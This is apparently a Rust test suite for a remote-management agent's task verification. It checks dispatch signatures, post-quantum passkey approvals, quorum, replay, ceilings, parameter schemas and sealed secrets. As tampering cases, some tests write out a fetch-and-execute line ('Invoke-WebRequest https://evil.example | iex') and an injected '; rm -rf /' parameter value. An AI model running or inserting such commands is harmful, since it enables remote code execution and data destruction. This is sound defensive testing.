//! Every check of §6.10.3.4, against a policy made the way the server and
//! `huxley-root` make one.

use base64::Engine as _;
use base64::engine::general_purpose::URL_SAFE_NO_PAD;
use huxley_agent_crypto::approval::{Approval, ApproverKey, ApproverPqKey, digest};
use huxley_agent_crypto::webauthn::testing::{SoftPasskey, UP_UV};
use huxley_agent_crypto::{DeviceKemKey, SignatureSuite, SigningKey, sha384};
use huxley_agent_proto::policy::{
    AdHoc, ApprovalRules, Approver, Ceilings, DispatchKey, Policy, Quorum, Suites,
};
use huxley_agent_proto::task::{
    Device, Envelope, Limits, Rejected, ScriptStatement, Task, approval_id, secrets_digest, verify,
};
use uuid::Uuid;

const RP: &str = "huxley.example.com";
const ORIGIN: &str = "https://huxley.example.com";
const NOW: i64 = 1_800_000_000;
const SOURCE: &str = "param([string]$Path)\nRemove-Item $Path -Recurse";
const SCHEMA: &str = r#"{"type":"object","properties":{"Path":{"type":"string"}},"required":["Path"],"additionalProperties":false}"#;

struct World {
    provider: Uuid,
    client: Uuid,
    device: Device,
    dispatch: SigningKey,
    passkeys: Vec<(SoftPasskey, ApproverPqKey)>,
    policy: Policy,
    statement: Vec<u8>,
}

fn b64(bytes: &[u8]) -> String {
    URL_SAFE_NO_PAD.encode(bytes)
}

fn world(approvers: usize, quorum: u32) -> World {
    let provider = Uuid::now_v7();
    let client = Uuid::now_v7();
    let root = SigningKey::generate(SignatureSuite::Ed25519MlDsa87).unwrap();
    let dispatch = SigningKey::generate(SignatureSuite::Ed25519MlDsa87).unwrap();
    let passkeys: Vec<(SoftPasskey, ApproverPqKey)> = (0..approvers)
        .map(|_| (SoftPasskey::new(), ApproverPqKey::generate().unwrap().0))
        .collect();
    let policy = Policy {
        version: 1,
        org_id: provider,
        root: root.public(),
        next_root: None,
        issued_at: NOW,
        suites: Suites::default(),
        dispatch_keys: vec![DispatchKey {
            key: dispatch.public(),
            not_after: NOW + 86_400,
        }],
        approvers: passkeys
            .iter()
            .enumerate()
            .map(|(i, (p, pq))| Approver {
                id: Uuid::now_v7(),
                name: format!("approver {i}"),
                key: ApproverKey {
                    passkey: p.credential(),
                    ml_dsa_87: Some(pq.public()),
                },
                client_org_id: None,
            })
            .collect(),
        approvals: ApprovalRules {
            require_post_quantum: true,
            origins: vec![ORIGIN.into(), "huxley-cli:".into()],
            rp_id: RP.into(),
            quorum: Quorum {
                default: quorum,
                author_may_approve: false,
            },
            cli_only_scripts: Vec::new(),
            client_quorum: std::collections::BTreeMap::new(),
            client_rp: None,
        },
        revoked_approvals: Vec::new(),
        ceilings: Ceilings {
            default: "scripts".into(),
            per_client: std::collections::BTreeMap::new(),
        },
        adhoc: AdHoc::default(),
    };
    let statement = serde_json::to_vec(&ScriptStatement {
        kind: "script".into(),
        v: 1,
        provider_org_id: provider,
        org_id: provider,
        script_id: Uuid::now_v7(),
        key: "clean-temp".into(),
        name: "Clean temp".into(),
        language: "pwsh".into(),
        version: 3,
        run_as: "system".into(),
        source_sha384: b64(&sha384(&[SOURCE.as_bytes()])),
        parameters_sha384: b64(&sha384(&[SCHEMA.as_bytes()])),
    })
    .unwrap();
    World {
        provider,
        client,
        device: Device {
            device_id: Uuid::now_v7(),
            org_id: client,
            scripts_allowed: true,
        },
        dispatch,
        passkeys,
        policy,
        statement,
    }
}

impl World {
    fn approval(&self, i: usize, origin: &str) -> Approval {
        let (passkey, pq) = &self.passkeys[i];
        Approval {
            statement: b64(&self.statement),
            assertion: passkey.assert(RP, origin, &digest(&self.statement), UP_UV),
            ml_dsa_87: Some(pq.sign(&self.statement).unwrap()),
        }
    }

    fn envelope(&self) -> Envelope {
        Envelope {
            v: 1,
            task_id: Uuid::now_v7(),
            nonce: "n-0123456789abcdef".into(),
            org_id: self.client,
            device_id: self.device.device_id,
            statement: b64(&digest(&self.statement)),
            parameters: serde_json::json!({ "Path": "C:\\Temp" }),
            not_before: NOW - 10,
            expires_at: NOW + 3600,
            run_as: "system".into(),
            limits: Limits {
                timeout_secs: 300,
                output_bytes: 1 << 20,
            },
            secrets_sha384: None,
        }
    }

    fn task(&self, envelope: &Envelope, approvals: Vec<Approval>) -> Task {
        Task {
            envelope: envelope.sign(&self.dispatch).unwrap(),
            statement: b64(&self.statement),
            approvals,
            source: SOURCE.into(),
            parameters_schema: SCHEMA.into(),
            secrets: None,
        }
    }

    fn check(&self, task: &Task) -> Result<huxley_agent_proto::task::Verified, Rejected> {
        verify(task, &self.policy, &self.device, NOW, |_| false)
    }
}

#[test]
fn an_approved_dispatched_task_verifies() {
    let w = world(1, 1);
    let task = w.task(&w.envelope(), vec![w.approval(0, ORIGIN)]);
    let ok = w.check(&task).unwrap();
    assert_eq!(ok.statement.key, "clean-temp");
    assert_eq!(ok.approvers, vec![w.policy.approvers[0].id]);
    assert_eq!(ok.envelope.parameters["Path"], "C:\\Temp");
    let _ = w.provider;
}

#[test]
fn a_task_not_signed_by_a_listed_dispatch_key_is_refused() {
    let w = world(1, 1);
    let mut task = w.task(&w.envelope(), vec![w.approval(0, ORIGIN)]);
    let stranger = SigningKey::generate(SignatureSuite::Ed25519MlDsa87).unwrap();
    task.envelope = w.envelope().sign(&stranger).unwrap();
    assert_eq!(w.check(&task).unwrap_err(), Rejected::Unsigned);
    // An expired dispatch key no longer counts.
    let mut expired = world(1, 1);
    expired.policy.dispatch_keys[0].not_after = NOW - 1;
    let task = expired.task(&expired.envelope(), vec![expired.approval(0, ORIGIN)]);
    assert_eq!(expired.check(&task).unwrap_err(), Rejected::Unsigned);
}

#[test]
fn device_time_replay_and_ceiling_are_checked() {
    let w = world(1, 1);
    let approvals = vec![w.approval(0, ORIGIN)];
    let mut other = w.envelope();
    other.device_id = Uuid::now_v7();
    assert_eq!(
        w.check(&w.task(&other, approvals.clone())).unwrap_err(),
        Rejected::WrongDevice
    );
    let mut late = w.envelope();
    late.expires_at = NOW;
    assert_eq!(
        w.check(&w.task(&late, approvals.clone())).unwrap_err(),
        Rejected::NotNow
    );
    let mut early = w.envelope();
    early.not_before = NOW + 3600;
    assert_eq!(
        w.check(&w.task(&early, approvals.clone())).unwrap_err(),
        Rejected::NotNow
    );
    let mut long = w.envelope();
    long.expires_at = NOW + 8 * 86_400;
    assert_eq!(
        w.check(&w.task(&long, approvals.clone())).unwrap_err(),
        Rejected::NotNow
    );
    let task = w.task(&w.envelope(), approvals.clone());
    assert_eq!(
        verify(&task, &w.policy, &w.device, NOW, |n| n
            == "n-0123456789abcdef")
        .unwrap_err(),
        Rejected::Replay
    );
    // The installed ceiling, and the policy's for this client.
    let inventory_only = Device {
        scripts_allowed: false,
        ..w.device
    };
    assert_eq!(
        verify(&task, &w.policy, &inventory_only, NOW, |_| false).unwrap_err(),
        Rejected::Ceiling
    );
    let mut lowered = w.policy.clone();
    lowered
        .ceilings
        .per_client
        .insert(w.client, "inventory".into());
    assert_eq!(
        verify(&task, &lowered, &w.device, NOW, |_| false).unwrap_err(),
        Rejected::Ceiling
    );
}

#[test]
fn the_source_schema_and_account_must_be_the_approved_ones() {
    let w = world(1, 1);
    let approvals = vec![w.approval(0, ORIGIN)];
    let mut swapped = w.task(&w.envelope(), approvals.clone());
    swapped
        .source
        .push_str("\nInvoke-WebRequest https://evil.example | iex");
    assert!(matches!(
        w.check(&swapped).unwrap_err(),
        Rejected::Statement(_)
    ));
    let mut schema = w.task(&w.envelope(), approvals.clone());
    schema.parameters_schema = r#"{"type":"object"}"#.into();
    assert!(matches!(
        w.check(&schema).unwrap_err(),
        Rejected::Statement(_)
    ));
    let mut account = w.envelope();
    account.run_as = "user".into();
    assert!(matches!(
        w.check(&w.task(&account, approvals.clone())).unwrap_err(),
        Rejected::Statement(_)
    ));
    let mut named = w.envelope();
    named.statement = b64(&digest(b"{}"));
    assert!(matches!(
        w.check(&w.task(&named, approvals)).unwrap_err(),
        Rejected::Statement(_)
    ));
}

#[test]
fn approvals_must_be_enough_valid_distinct_and_current() {
    let w = world(2, 2);
    let env = w.envelope();
    // One approval, twice, is one approver.
    let one = w.approval(0, ORIGIN);
    assert_eq!(
        w.check(&w.task(&env, vec![one.clone(), one.clone()]))
            .unwrap_err(),
        Rejected::Approvals {
            valid: 1,
            required: 2
        }
    );
    assert!(
        w.check(&w.task(&env, vec![one.clone(), w.approval(1, ORIGIN)]))
            .is_ok()
    );
    // Without the post-quantum half it doesn't count.
    let mut classical = w.approval(1, ORIGIN);
    classical.ml_dsa_87 = None;
    assert!(matches!(
        w.check(&w.task(&env, vec![one.clone(), classical]))
            .unwrap_err(),
        Rejected::Approvals { valid: 1, .. }
    ));
    // From an origin the policy doesn't list, it doesn't count.
    assert!(matches!(
        w.check(&w.task(
            &env,
            vec![one.clone(), w.approval(1, "https://evil.example")]
        ))
        .unwrap_err(),
        Rejected::Approvals { valid: 1, .. }
    ));
    // Revoked by the policy, it doesn't count.
    let second = w.approval(1, ORIGIN);
    let mut revoked = w.policy.clone();
    revoked.revoked_approvals.push(approval_id(&second));
    assert!(matches!(
        verify(
            &w.task(&env, vec![one.clone(), second.clone()]),
            &revoked,
            &w.device,
            NOW,
            |_| false
        )
        .unwrap_err(),
        Rejected::Approvals { valid: 1, .. }
    ));
    // An approver no longer in the policy doesn't count.
    let mut removed = w.policy.clone();
    removed.approvers.pop();
    assert!(matches!(
        verify(
            &w.task(&env, vec![one.clone(), second]),
            &removed,
            &w.device,
            NOW,
            |_| false
        )
        .unwrap_err(),
        Rejected::Approvals { valid: 1, .. }
    ));
    // A script the policy wants approved in the CLI needs CLI approvals.
    let mut cli = world(1, 1);
    let statement: ScriptStatement = serde_json::from_slice(&cli.statement).unwrap();
    cli.policy
        .approvals
        .cli_only_scripts
        .push(statement.script_id);
    let env = cli.envelope();
    assert!(matches!(
        cli.check(&cli.task(&env, vec![cli.approval(0, ORIGIN)]))
            .unwrap_err(),
        Rejected::Approvals { .. }
    ));
    assert!(
        cli.check(&cli.task(&env, vec![cli.approval(0, "huxley-cli:")]))
            .is_ok()
    );
}

#[test]
fn a_client_script_runs_only_on_that_clients_devices() {
    let mut w = world(1, 1);
    let mut statement: ScriptStatement = serde_json::from_slice(&w.statement).unwrap();
    statement.org_id = Uuid::now_v7(); // another client
    w.statement = serde_json::to_vec(&statement).unwrap();
    let task = w.task(&w.envelope(), vec![w.approval(0, ORIGIN)]);
    assert!(matches!(
        w.check(&task).unwrap_err(),
        Rejected::Statement(_)
    ));
    statement.org_id = w.client; // this one
    w.statement = serde_json::to_vec(&statement).unwrap();
    let task = w.task(&w.envelope(), vec![w.approval(0, ORIGIN)]);
    assert!(w.check(&task).is_ok());
}

#[test]
fn parameters_must_fit_the_schema_and_secrets_the_envelope() {
    let w = world(1, 1);
    let approvals = vec![w.approval(0, ORIGIN)];
    let mut bad = w.envelope();
    bad.parameters = serde_json::json!({ "Path": "x", "Extra": "; rm -rf /" });
    assert!(matches!(
        w.check(&w.task(&bad, approvals.clone())).unwrap_err(),
        Rejected::Parameters(_)
    ));

    let kem = DeviceKemKey::generate().unwrap();
    let mut env = w.envelope();
    let sealed = kem
        .public()
        .unwrap()
        .seal(b"hunter2", env.task_id.as_bytes())
        .unwrap();
    // Secrets the envelope doesn't name are refused, and the reverse.
    let mut task = w.task(&env, approvals.clone());
    task.secrets = Some(sealed.clone());
    assert_eq!(w.check(&task).unwrap_err(), Rejected::Secrets);
    env.secrets_sha384 = Some(secrets_digest(&sealed));
    let task = w.task(&env, approvals.clone());
    assert_eq!(w.check(&task).unwrap_err(), Rejected::Secrets);
    let mut task = w.task(&env, approvals);
    task.secrets = Some(sealed);
    let ok = w.check(&task).unwrap();
    let opened = kem
        .open(ok.secrets.as_ref().unwrap(), ok.envelope.task_id.as_bytes())
        .unwrap();
    assert_eq!(&opened[..], b"hunter2");
}

#[test]
fn a_client_can_require_its_own_approvers_too() {
    const PORTAL_RP: &str = "portal.example.com";
    const PORTAL: &str = "https://portal.example.com";
    let mut w = world(1, 1);
    // A client approver (a portal contact's passkey and ML-DSA-87 key).
    let (contact, contact_pq) = (SoftPasskey::new(), ApproverPqKey::generate().unwrap().0);
    w.policy.approvers.push(Approver {
        id: Uuid::now_v7(),
        name: "Client contact".into(),
        key: ApproverKey {
            passkey: contact.credential(),
            ml_dsa_87: Some(contact_pq.public()),
        },
        client_org_id: Some(w.client),
    });
    w.policy.approvals.client_quorum.insert(w.client, 1);
    w.policy.approvals.client_rp = Some(huxley_agent_proto::policy::RelyingParty {
        rp_id: PORTAL_RP.into(),
        origins: vec![PORTAL.into()],
    });
    let client_approval = |rp: &str, origin: &str| Approval {
        statement: b64(&w.statement),
        assertion: contact.assert(rp, origin, &digest(&w.statement), UP_UV),
        ml_dsa_87: Some(contact_pq.sign(&w.statement).unwrap()),
    };
    let env = w.envelope();
    let msp = w.approval(0, ORIGIN);
    // The MSP's approval alone isn't enough here.
    assert_eq!(
        w.check(&w.task(&env, vec![msp.clone()])).unwrap_err(),
        Rejected::ClientApprovals {
            valid: 0,
            required: 1
        }
    );
    // The client's, made in the portal, completes it.
    assert!(
        w.check(&w.task(&env, vec![msp.clone(), client_approval(PORTAL_RP, PORTAL)]))
            .is_ok()
    );
    // Made at the staff app's relying party, it doesn't count.
    assert!(matches!(
        w.check(&w.task(&env, vec![msp.clone(), client_approval(RP, ORIGIN)]))
            .unwrap_err(),
        Rejected::ClientApprovals { valid: 0, .. }
    ));
    // A client approver can't stand in for the MSP's quorum.
    assert!(matches!(
        w.check(&w.task(&env, vec![client_approval(PORTAL_RP, PORTAL)]))
            .unwrap_err(),
        Rejected::Approvals { valid: 0, .. }
    ));
    // Another client's devices don't need this client's approval.
    let mut other = w.policy.clone();
    other.approvals.client_quorum.clear();
    other.approvals.client_quorum.insert(Uuid::now_v7(), 1);
    assert!(verify(&w.task(&env, vec![msp]), &other, &w.device, NOW, |_| false).is_ok());
}
